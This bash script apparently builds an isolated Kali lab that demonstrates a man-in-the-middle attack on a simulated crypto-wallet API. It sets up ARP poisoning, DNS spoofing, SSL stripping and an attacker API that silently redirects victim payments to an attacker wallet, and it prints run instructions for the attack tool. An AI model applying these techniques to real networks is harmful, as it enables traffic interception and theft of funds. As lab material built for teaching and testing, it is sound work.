#!/usr/bin/env bash
# Build a self-contained MITM lab inside Kali using network namespaces.
# LAB USE ONLY. Linux only (run on Kali as root). Nothing outside Kali is touched
# except the documented host NAT/forwarding rules recorded in state/host-state.
#
# Topology:
#   labbr0  = "LAN" switch + gateway 10.0.0.1
#             normal API HTTPS :443 (host), normal HTTP redirect :80, normal DNS :53
#   victim ns    lab0 10.0.0.2  default -> 10.0.0.1  (runs victim.py)
#   attacker ns  lab0 10.0.0.3  default -> 10.0.0.1  (runs `attack run` + attacker API :443)
#
# Normal baseline: victim resolves api-lab.tera-finance.io -> 10.0.0.1, HTTP
# redirects to HTTPS normal API (self-signed in demo-lab; real cert on VPS).
# Attack: ARP + DNS spoof answer the Kali IP 10.0.0.3; strip proxy :80->:10000
# fetches attacker API HTTPS :443 (self-signed, verify off) and serves stripped
# HTTP to the victim. Real devnet RPC is used (Kali needs internet).
set -euo pipefail

if [[ $EUID -ne 0 ]]; then echo "run as root:  sudo bash $0" >&2; exit 1; fi
if [[ "$(uname -s)" != "Linux" ]]; then echo "Linux/Kali only." >&2; exit 1; fi

BR=labbr0
GW=10.0.0.1
VIC=10.0.0.2
ATK=10.0.0.3
MASK=24
DOMAIN="${WALLET_DOMAIN:-api-lab.tera-finance.io}"

HERE="$(cd "$(dirname "$0")" && pwd)"
STATE="$HERE/state"
mkdir -p "$STATE"
if [[ -n "${REPO_ATTACKER:-}" ]]; then
  :
elif [[ -d "$HERE/../attacker" ]]; then
  REPO_ATTACKER="$(cd "$HERE/../attacker" && pwd)"
else
  REPO_ATTACKER="$HERE/../attacker"
fi
API_DIR="$(cd "$HERE/../simulated-api" && pwd)"

echo "[lab] tearing down any previous lab…"
bash "$HERE/netns_lab_down.sh" >/dev/null 2>&1 || true

# Ensure API venv + deps (network needed once).
if [[ ! -x "$API_DIR/.venv/bin/uvicorn" ]]; then
  echo "[lab] creating simulated-api/.venv…"
  python3 -m venv "$API_DIR/.venv"
fi
echo "[lab] installing/updating API requirements…"
"$API_DIR/.venv/bin/pip" install -q -r "$API_DIR/requirements.txt"
API_PY="$API_DIR/.venv/bin/python"
UVICORN="$API_DIR/.venv/bin/uvicorn"

ATK_WALLET="$STATE/attacker-wallet.json"
if [[ -f "$ATK_WALLET" ]]; then
  ATTACKER_PUBKEY="$("$API_PY" -c 'import json,sys; print(json.load(open(sys.argv[1]))["pubkey"])' "$ATK_WALLET")"
else
  ATTACKER_PUBKEY="$("$API_PY" "$API_DIR/scripts/generate_attacker_wallet.py" --out "$ATK_WALLET" | sed -n 's/^ATTACKER_PUBKEY=//p')"
fi
CERT_DIR="$API_DIR/certs"
DOMAIN="$DOMAIN" bash "$API_DIR/deploy/gen-selfsigned-cert.sh" >/dev/null

echo "[lab] creating bridge $BR (gateway $GW)…"
ip link add "$BR" type bridge
[[ -e /proc/sys/net/bridge/bridge-nf-call-iptables ]] && \
  sysctl -qw net.bridge.bridge-nf-call-iptables=0 || true
ip addr add "$GW/$MASK" dev "$BR"
ip link set "$BR" up

echo "[lab] creating namespaces + veth links…"
ip netns add victim
ip netns add attacker
ip link add lab0 netns victim   type veth peer name v-vic
ip link add lab0 netns attacker type veth peer name v-atk
ip link set v-vic master "$BR"; ip link set v-vic up
ip link set v-atk master "$BR"; ip link set v-atk up

echo "[lab] configuring victim ns ($VIC)…"
ip netns exec victim ip link set lo up
ip netns exec victim ip link set lab0 up
ip netns exec victim ip addr add "$VIC/$MASK" dev lab0
ip netns exec victim ip route add default via "$GW"

echo "[lab] configuring attacker ns ($ATK)…"
ip netns exec attacker ip link set lo up
ip netns exec attacker ip link set lab0 up
ip netns exec attacker ip addr add "$ATK/$MASK" dev lab0
ip netns exec attacker ip route add default via "$GW"
ip netns exec attacker sysctl -qw net.ipv4.ip_forward=1
ip netns exec attacker sysctl -qw net.ipv4.conf.all.rp_filter=0
ip netns exec attacker sysctl -qw net.ipv4.conf.lab0.rp_filter=0
ip netns exec attacker iptables -A FORWARD -p udp --dport 53 -j DROP

# Resolver for attacker namespace so attacker API can reach devnet RPC via NAT.
mkdir -p /etc/netns/attacker
printf 'nameserver 1.1.1.1\nnameserver 8.8.8.8\n' > /etc/netns/attacker/resolv.conf
mkdir -p /etc/netns/victim
echo "nameserver $GW" > /etc/netns/victim/resolv.conf

echo "[lab] enabling host NAT so attacker API can reach Solana devnet…"
HOST_STATE="$STATE/host-state"
if [[ ! -f "$HOST_STATE" ]]; then
  {
    echo "FWD_PRIOR=$(cat /proc/sys/net/ipv4/ip_forward)"
    echo "FWD_ACCEPT_ADDED=0"
    echo "NAT_ADDED=0"
  } > "$HOST_STATE"
fi
# shellcheck disable=SC1090
source "$HOST_STATE"
sysctl -qw net.ipv4.ip_forward=1
if [[ "${FWD_ACCEPT_ADDED:-0}" != "1" ]] && ! iptables -C FORWARD -s 10.0.0.0/24 -j ACCEPT 2>/dev/null; then
  iptables -I FORWARD 1 -s 10.0.0.0/24 -j ACCEPT
  FWD_ACCEPT_ADDED=1
fi
if [[ "${NAT_ADDED:-0}" != "1" ]] && ! iptables -t nat -C POSTROUTING -s 10.0.0.0/24 ! -o "$BR" -j MASQUERADE 2>/dev/null; then
  iptables -t nat -A POSTROUTING -s 10.0.0.0/24 ! -o "$BR" -j MASQUERADE
  NAT_ADDED=1
fi
{
  echo "FWD_PRIOR=$FWD_PRIOR"
  echo "FWD_ACCEPT_ADDED=$FWD_ACCEPT_ADDED"
  echo "NAT_ADDED=$NAT_ADDED"
} > "$HOST_STATE"

echo "[lab] making the ARP poison land reliably in this nested lab…"
VIC_MAC="$(ip netns exec victim cat /sys/class/net/lab0/address)"
BR_MAC="$(cat /sys/class/net/$BR/address)"
ip netns exec attacker ip neigh replace "$GW" lladdr "$BR_MAC" dev lab0 nud permanent
if command -v arptables >/dev/null 2>&1; then
  arptables -F 2>/dev/null || true
  arptables -A OUTPUT -o "$BR" --opcode Reply -s "$GW" --destination-mac "$VIC_MAC" -j DROP
else
  echo "[lab]   WARNING: arptables not found -- ARP poisoning may be unreliable" >&2
fi

echo "[lab] starting normal DNS ($GW:53) + HTTP->HTTPS redirect ($GW:80)…"
nohup python3 "$HERE/dns_normal.py" --host "$GW" --domain "$DOMAIN" --ip "$GW" \
  >"$STATE/dns-normal.log" 2>&1 &
echo $! > "$STATE/dns-normal.pid"
nohup python3 "$HERE/http_redirect.py" --host "$GW" --domain "$DOMAIN" \
  >"$STATE/http-redirect.log" 2>&1 &
echo $! > "$STATE/http-redirect.pid"

echo "[lab] starting NORMAL API on host $GW:443 (self-signed demo cert)…"
(
  cd "$API_DIR"
  API_ROLE=normal ATTACKER_PUBKEY="$ATTACKER_PUBKEY" \
    API_DOMAIN="$DOMAIN" \
    LOG_FILE="$STATE/normal-requests.log" \
    ATTACKER_EVENTS_FILE="$STATE/normal-events.log" \
    nohup "$UVICORN" main:app --app-dir "$API_DIR" --host "$GW" --port 443 \
      --ssl-certfile "$CERT_DIR/cert.pem" --ssl-keyfile "$CERT_DIR/key.pem" \
      >"$STATE/normal-api.log" 2>&1 &
  echo $! > "$STATE/normal-api.pid"
)

echo "[lab] starting ATTACKER API inside attacker ns ($ATK:443, self-signed)…"
nohup ip netns exec attacker env \
  API_ROLE=attacker ATTACKER_PUBKEY="$ATTACKER_PUBKEY" API_DOMAIN="$DOMAIN" \
  SOLANA_RPC_URL="${SOLANA_RPC_URL:-https://api.devnet.solana.com}" \
  LOG_FILE="$STATE/attacker-requests.log" \
  ATTACKER_EVENTS_FILE="$STATE/attacker-events.log" \
  "$UVICORN" main:app --app-dir "$API_DIR" --host 0.0.0.0 --port 443 \
    --ssl-certfile "$CERT_DIR/cert.pem" --ssl-keyfile "$CERT_DIR/key.pem" \
  >"$STATE/attacker-api.log" 2>&1 &
echo $! > "$STATE/attacker-api.pid"

echo "[lab] starting attacker ARP responder (answers who-has $GW)…"
nohup ip netns exec attacker env RESP_IFACE=lab0 RESP_GW="$GW" \
  python3 "$HERE/arp_responder.py" >"$STATE/arp_responder.log" 2>&1 &
echo $! > "$STATE/arp_responder.pid"

echo "[lab] starting victim background traffic (ping $GW)…"
nohup ip netns exec victim bash -c "exec -a netns-victim-bg-ping ping -i 1 $GW" \
  >/dev/null 2>&1 &
echo $! > "$STATE/victim-ping.pid"

sleep 2
cat <<EOF

==================================================================
 LAB IS UP.  domain=$DOMAIN  gateway/normal=$GW  attacker=$ATK
 attacker wallet: $ATTACKER_PUBKEY
==================================================================

1) NORMAL BASELINE (before starting the attack):
   sudo ip netns exec victim "$API_PY" "$HERE/victim.py" --base-url http://$DOMAIN
   # receiver balance should increase; display == payload.

2) START THE ATTACK (terminal 2):
   cd "$REPO_ATTACKER"
   sudo ip netns exec attacker \\
       python3 -m attack run --authorized --ssl-strip \\
       --domain $DOMAIN --interface lab0 --expected-subnet 10.0.0.0/24
   # no --vps-ip: auto-detected Kali IP inside attacker ns is $ATK
   # wait until: state=Running ... workers=forwarding:ok,arp_dns:ok,ssl_strip:ok
   # intercepted DNS/HTTP are excluded from the forwarding check; other IPv4 traffic must forward.

3) ATTACK RUN OF THE VICTIM (after ~10s, same domain/URL):
   sudo ip netns exec victim "$API_PY" "$HERE/victim.py" --base-url http://$DOMAIN
   # final URL stays HTTP; display shows Receiver but payload pays attacker;
   # receiver balance unchanged; attacker API dashboard shows the event.

4) OPERATOR VIEW (from host, self-signed warning expected):
   curl -k https://$ATK/attacker
   curl -k https://$ATK/api/v1/attacker/status

5) WATCH THE WIRE (cleartext proof):
   sudo tcpdump -i $BR -An 'tcp port 80 or udp port 53'

Logs: $STATE/{normal-api,attacker-api,normal-requests,attacker-requests,attacker-events}.log
Teardown (restores host forwarding/NAT + removes namespaces):
   sudo bash "$HERE/netns_lab_down.sh"
EOF
